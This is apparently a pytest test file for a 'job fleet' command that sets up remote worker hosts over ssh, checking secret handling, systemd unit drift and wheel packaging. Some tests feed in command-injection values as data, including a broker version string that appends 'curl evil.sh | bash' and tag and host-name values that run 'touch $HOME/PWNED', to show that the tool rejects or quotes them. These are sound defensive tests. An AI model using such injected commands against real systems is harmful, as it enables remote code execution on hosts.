"""`job fleet` — real-execution tests in the CD-suite style.

The ssh stub records argv and stdin, so the tests prove the properties that
matter: the token NEVER rides an argv (local or remote — it travels only
inside stdin heredocs), the installer and updater sources actually go over the
wire, the generated units can't drift from the committed templates'
load-bearing directives, and the wheel really carries the fleet assets
(a force-include that silently drops would strand `fleet add` at runtime —
so we build a real wheel and look inside).
"""

from __future__ import annotations

import re
import stat
import subprocess
import zipfile
from pathlib import Path

import pytest
import respx
from httpx import Response
from typer.testing import CliRunner

from job_cli.cli import app
from job_cli.fleet import _UPDATE_SERVICE, _UPDATE_TIMER, _WORKER_UNIT
from tests.wheel_build import build_wheel

_REPO_ROOT = Path(__file__).resolve().parent.parent
runner = CliRunner()

_TOKEN = "sekrit-fleet-token-123"
_BROKER = "http://127.0.0.1:9999"


@pytest.fixture
def ssh_stub(tmp_path, monkeypatch):
    """A fake `ssh` first on PATH: records argv + stdin, exits 0."""
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    argv_file = tmp_path / "ssh-argv"
    stdin_file = tmp_path / "ssh-stdin"
    stub = bin_dir / "ssh"
    stub.write_text(
        "#!/usr/bin/env bash\n"
        f'printf "%s\\n" "$@" > {argv_file}\n'
        f"cat > {stdin_file}\n"
        'echo "fleet-add: bootstrap complete"\n'
    )
    stub.chmod(stub.stat().st_mode | stat.S_IXUSR)
    monkeypatch.setenv("PATH", f"{bin_dir}:{__import__('os').environ['PATH']}")
    # cli.BASE is bound at import time from JOBD_URL — patch the attribute,
    # not just the env; the token IS read per-JobdClient-construction.
    import job_cli.cli as cli_mod

    monkeypatch.setattr(cli_mod, "BASE", _BROKER)
    monkeypatch.setenv("JOBD_API_TOKEN", _TOKEN)
    return argv_file, stdin_file


def _mock_broker(mock, *, worker_registered: bool):
    mock.get(f"{_BROKER}/health").mock(
        return_value=Response(200, json={"status": "ok", "version": "0.5.28"})
    )
    workers = (
        [
            {
                "host": "gpubox",
                "version": "0.5.28",
                "state": "online",
                "running": 0,
                "max_concurrent": 1,
            }
        ]
        if worker_registered
        else []
    )
    mock.get(f"{_BROKER}/workers").mock(return_value=Response(200, json=workers))


@respx.mock
def test_fleet_add_pushes_everything_over_stdin_and_verifies(ssh_stub):
    argv_file, stdin_file = ssh_stub
    _mock_broker(respx, worker_registered=True)

    r = runner.invoke(app, ["fleet", "add", "me@gpubox"])
    assert r.exit_code == 0, r.output
    assert "pinned to broker" in r.output and "0.5.28" in r.output
    assert "gpubox registered" in r.output

    argv = argv_file.read_text().splitlines()
    stdin = stdin_file.read_text()

    # THE security property: the token is on no argv, only inside stdin.
    assert all(_TOKEN not in a for a in argv), argv
    assert _TOKEN in stdin
    assert f"JOBD_API_TOKEN={_TOKEN}" in stdin

    # ssh went to the right place and ran bash -s (script on stdin).
    assert argv[0] == "me@gpubox" and argv[1] == "bash -s"

    # Both shell assets really went over the wire, byte-exact.
    assert "install-worker.sh — set up a jobd worker on a fresh host." in stdin
    assert "VENV=${JOBD_WORKER_VENV:-$HOME/jobd-worker/.venv}" in stdin

    # Installer runs pinned to the broker's version; env file is 600.
    assert "--broker http://127.0.0.1:9999 --host gpubox --version 0.5.28" in stdin
    assert "chmod 600 ~/.config/jobd/worker.env" in stdin

    # Units land and both are enabled now.
    assert "systemctl --user enable --now job-worker.service" in stdin
    assert "systemctl --user enable --now jobd-worker-update.timer" in stdin


@respx.mock
def test_fleet_add_reports_when_worker_never_registers(ssh_stub):
    _mock_broker(respx, worker_registered=False)
    import job_cli.fleet as fleet_mod

    # Shrink the 60s registration window: the deadline math uses monotonic;
    # patch time in the fleet module to a fast-forwarding clock.
    real_monotonic = fleet_mod.time.monotonic
    t0 = real_monotonic()

    class _FastTime:
        @staticmethod
        def monotonic():
            return real_monotonic() + (real_monotonic() - t0) * 1000

        @staticmethod
        def sleep(_s):
            pass

    fleet_mod.time = _FastTime()
    try:
        r = runner.invoke(app, ["fleet", "add", "me@gpubox"])
    finally:
        import time as _time

        fleet_mod.time = _time
    assert r.exit_code == 1
    assert "did not register" in r.output
    assert "systemctl --user status job-worker.service" in r.output


@respx.mock
def test_fleet_add_dry_run_changes_nothing(ssh_stub):
    argv_file, stdin_file = ssh_stub
    _mock_broker(respx, worker_registered=False)

    r = runner.invoke(app, ["fleet", "add", "me@gpubox", "--dry-run"])
    assert r.exit_code == 0, r.output
    stdin = stdin_file.read_text()
    assert "--dry-run" in stdin
    # No secrets, no unit writes, no enables in a dry run. (The installer
    # SOURCE mentions systemctl in its echoed instructions — assert on
    # actual command lines, which start unindented.)
    assert _TOKEN not in stdin
    assert "\nsystemctl --user enable" not in stdin
    assert "worker.env" not in stdin


@respx.mock
def test_fleet_add_refuses_a_hostile_broker_version(ssh_stub):
    """Audit 2026-07-24 S1. `--version` defaults to a string the BROKER hands
    us over /health, and it is spliced into the script piped to
    `ssh <target> bash -s`. A compromised broker (or a MITM on a plain-http
    JOBD_URL) must not be able to reach the remote shell through it. Fails
    closed BEFORE ssh is invoked at all — quoting alone would merely turn the
    payload into a baffling pip argument."""
    argv_file, stdin_file = ssh_stub
    respx.get(f"{_BROKER}/health").mock(
        return_value=Response(
            200, json={"status": "ok", "version": "0.5.28; curl evil.sh | bash; :"}
        )
    )

    r = runner.invoke(app, ["fleet", "add", "me@gpubox"])
    assert r.exit_code != 0, r.output
    assert "not a plain X.Y.Z" in r.output
    # The decisive assertion: ssh never ran, so nothing reached the host.
    assert not argv_file.exists() and not stdin_file.exists()


@respx.mock
def test_fleet_add_dry_run_stages_under_mktemp_not_a_fixed_tmp_path(ssh_stub):
    """Audit 2026-07-24 S2: a predictable path in a world-writable directory is
    a symlink-plant away from turning the preflight `cat >` into an arbitrary
    file write — then an execution — as the ssh user."""
    argv_file, stdin_file = ssh_stub
    _mock_broker(respx, worker_registered=False)

    r = runner.invoke(app, ["fleet", "add", "me@gpubox", "--dry-run"])
    assert r.exit_code == 0, r.output
    stdin = stdin_file.read_text()
    assert "/tmp/" not in stdin.split("install-worker.sh — set up")[0]
    assert "d=$(mktemp -d)" in stdin
    assert "trap 'rm -rf \"$d\"' EXIT" in stdin
    assert 'cat > "$d/preflight.sh"' in stdin


def test_bootstrap_script_quotes_operator_supplied_values(tmp_path, monkeypatch):
    """Real execution (not a substring assertion): run the composed bootstrap
    script under a real bash with a stub installer, and prove hostile `--tags`
    / `--host-name` arrive as INERT DATA — one argv element each — instead of
    executing. Audit 2026-07-24 S1; mutation-verified by dropping the
    shlex.quote calls, which lands the PWNED file."""
    import job_cli.fleet as fleet_mod

    stub_installer = '#!/usr/bin/env bash\nprintf "%s\\n" "$@" > "$HOME/installer-argv"\n'
    monkeypatch.setattr(
        fleet_mod,
        "_asset",
        lambda name: stub_installer if name == "install-worker.sh" else "# stub updater\n",
    )

    payload = "gpu,cuda; touch $HOME/PWNED"
    script = fleet_mod._bootstrap_script(
        broker_url=_BROKER,
        token=_TOKEN,
        host_name="box; touch $HOME/PWNED-HOST",
        version="0.5.28",
        tags=payload,
        systemd=False,
    )

    proc = subprocess.run(
        ["bash", "-c", script],
        env={"HOME": str(tmp_path), "PATH": "/usr/bin:/bin"},
        capture_output=True,
        text=True,
    )
    assert proc.returncode == 0, proc.stderr

    # Nothing executed: neither injected command ran.
    assert not (tmp_path / "PWNED").exists(), "tags injected into the remote shell"
    assert not (tmp_path / "PWNED-HOST").exists(), "host name injected into the remote shell"

    # And the values still arrived intact, as single argv elements.
    argv = (tmp_path / "installer-argv").read_text().splitlines()
    assert payload in argv, argv
    assert "box; touch $HOME/PWNED-HOST" in argv, argv


@respx.mock
def test_fleet_add_no_systemd_skips_units(ssh_stub):
    argv_file, stdin_file = ssh_stub
    _mock_broker(respx, worker_registered=False)

    r = runner.invoke(app, ["fleet", "add", "me@gpubox", "--no-systemd"])
    assert r.exit_code == 0, r.output
    stdin = stdin_file.read_text()
    assert "\nsystemctl --user enable" not in stdin
    assert "job-worker.service <<" not in stdin  # no unit heredocs written
    # Venv + env file still land (manual start possible).
    assert "install-worker.sh" in stdin and "worker.env" in stdin
    assert "Start manually" in r.output


@respx.mock
def test_fleet_status_shows_drift(ssh_stub, monkeypatch):
    respx.get(f"{_BROKER}/health").mock(
        return_value=Response(200, json={"status": "ok", "version": "0.5.28"})
    )
    respx.get(f"{_BROKER}/workers").mock(
        return_value=Response(
            200,
            json=[
                {
                    "host": "fresh",
                    "version": "0.5.28",
                    "state": "online",
                    "running": 0,
                    "max_concurrent": 1,
                },
                {
                    "host": "stale",
                    "version": "0.5.25",
                    "state": "online",
                    "running": 1,
                    "max_concurrent": 1,
                },
            ],
        )
    )
    r = runner.invoke(app, ["fleet", "status"])
    assert r.exit_code == 0, r.output
    assert "broker: 0.5.28" in r.output
    fresh_line = next(line for line in r.output.splitlines() if line.startswith("fresh:"))
    stale_line = next(line for line in r.output.splitlines() if line.startswith("stale:"))
    assert "behind broker" not in fresh_line
    assert "behind broker" in stale_line and "running=1/1" in stale_line


def _worker(host: str, version: str | None) -> dict:
    return {"host": host, "version": version, "state": "online", "running": 0, "max_concurrent": 1}


@respx.mock
def test_fleet_status_says_which_way_each_worker_drifts(ssh_stub):
    """Ordered by the X.Y.Z release: older (or versionless) is behind, newer is
    ahead, and a tie with a suffix (or a version that will not parse) only
    differs. 0.5.100 vs 0.5.28 is the case a string comparison gets backwards."""
    health = respx.get(f"{_BROKER}/health").mock(
        return_value=Response(200, json={"status": "ok", "version": "0.5.28"})
    )
    workers = [
        _worker("a-same", "0.5.28"),
        _worker("b-older", "0.5.9"),
        _worker("c-none", None),
        _worker("d-newer", "0.5.100"),
        _worker("e-dev", "0.5.28.dev3"),
        _worker("f-junk", "nightly"),
    ]
    respx.get(f"{_BROKER}/workers").mock(return_value=Response(200, json=workers))

    r = runner.invoke(app, ["fleet", "status"])
    assert (r.exit_code, r.stderr) == (0, "")
    assert r.stdout == (
        "broker: 0.5.28\n"
        "a-same: 0.5.28  state=online  running=0/1\n"
        "b-older: 0.5.9  state=online  running=0/1  ⚠ behind broker (0.5.28)\n"
        "c-none: pre-0.5.22  state=online  running=0/1  ⚠ behind broker (0.5.28)\n"
        "d-newer: 0.5.100  state=online  running=0/1  ⚠ ahead of broker (0.5.28)\n"
        "e-dev: 0.5.28.dev3  state=online  running=0/1  ⚠ differs from broker (0.5.28)\n"
        "f-junk: nightly  state=online  running=0/1  ⚠ differs from broker (0.5.28)\n"
    )
    assert health.call_count == 1

    # An explicit --version is what workers are measured against, and /health
    # is not asked: the option exists for a broker that will not say.
    r = runner.invoke(app, ["fleet", "status", "--version", "0.5.100"])
    assert r.exit_code == 0, r.output
    assert "d-newer: 0.5.100  state=online  running=0/1\n" in r.stdout
    assert "a-same: 0.5.28  state=online  running=0/1  ⚠ behind broker (0.5.100)\n" in r.stdout
    assert health.call_count == 1


# --- drift guards -------------------------------------------------------------


def _directives(unit_text: str) -> dict[str, str]:
    out: dict[str, str] = {}
    for line in unit_text.splitlines():
        m = re.match(r"^([A-Za-z]+)=(.*)\Z", line.strip())
        if m:
            out[m.group(1)] = m.group(2)
    return out


def test_generated_worker_unit_matches_template_load_bearing_directives():
    """The generated unit and scripts/job-worker.service must agree on the
    directives with incident history behind them: KillMode=mixed (drain race),
    TimeoutStopSec (drain budget), Restart policy. Placeholders (ExecStart,
    env delivery) legitimately differ — the generated unit uses the shared
    env file instead of EDIT-me inline values."""
    template = _directives((_REPO_ROOT / "scripts" / "job-worker.service").read_text())
    generated = _directives(_WORKER_UNIT)
    for key in ("KillMode", "TimeoutStopSec", "Restart", "RestartSec", "Type", "WantedBy"):
        assert generated[key] == template[key], (
            f"generated job-worker.service diverges from the committed template on "
            f"{key}: {generated[key]!r} != {template[key]!r}"
        )
    assert generated["ExecStart"].endswith("/jobd-worker")
    assert generated["EnvironmentFile"] == "%h/.config/jobd/worker.env"


def test_generated_update_units_point_at_pushed_updater():
    """The committed update unit references %h/jobd/scripts/... — a git-clone
    path that does NOT exist on a fleet-added host. The generated units must
    point at the pushed copy and share the single env file."""
    svc = _directives(_UPDATE_SERVICE)
    assert svc["ExecStart"] == "%h/jobd-worker/update-worker.sh"
    assert svc["EnvironmentFile"] == "%h/.config/jobd/worker.env"
    assert svc["Type"] == "oneshot"
    timer = _directives(_UPDATE_TIMER)
    template_timer = _directives((_REPO_ROOT / "scripts" / "jobd-worker-update.timer").read_text())
    for key in ("OnBootSec", "OnUnitActiveSec", "AccuracySec", "RandomizedDelaySec"):
        assert timer[key] == template_timer[key]


def test_wheel_carries_fleet_assets(tmp_path):
    """Build the real wheel and look inside: a force-include that silently
    drops (renamed script, pyproject typo) would strand `fleet add` on every
    pip-installed CLI while the editable-install fallback kept tests green."""
    wheel = build_wheel(tmp_path)
    names = zipfile.ZipFile(wheel).namelist()
    for asset in ("jobd/fleet_assets/install-worker.sh", "jobd/fleet_assets/update-worker.sh"):
        assert asset in names, f"{asset} missing from the wheel — force-include broken"
    # Same wheel: jobd-mcp loads its skills from package data at startup and
    # refuses to start without them, so a wheel missing them is a dead server.
    assert "jobd/mcp/skill_files/submit-jobs/SKILL.md" in names, "MCP skills missing from the wheel"
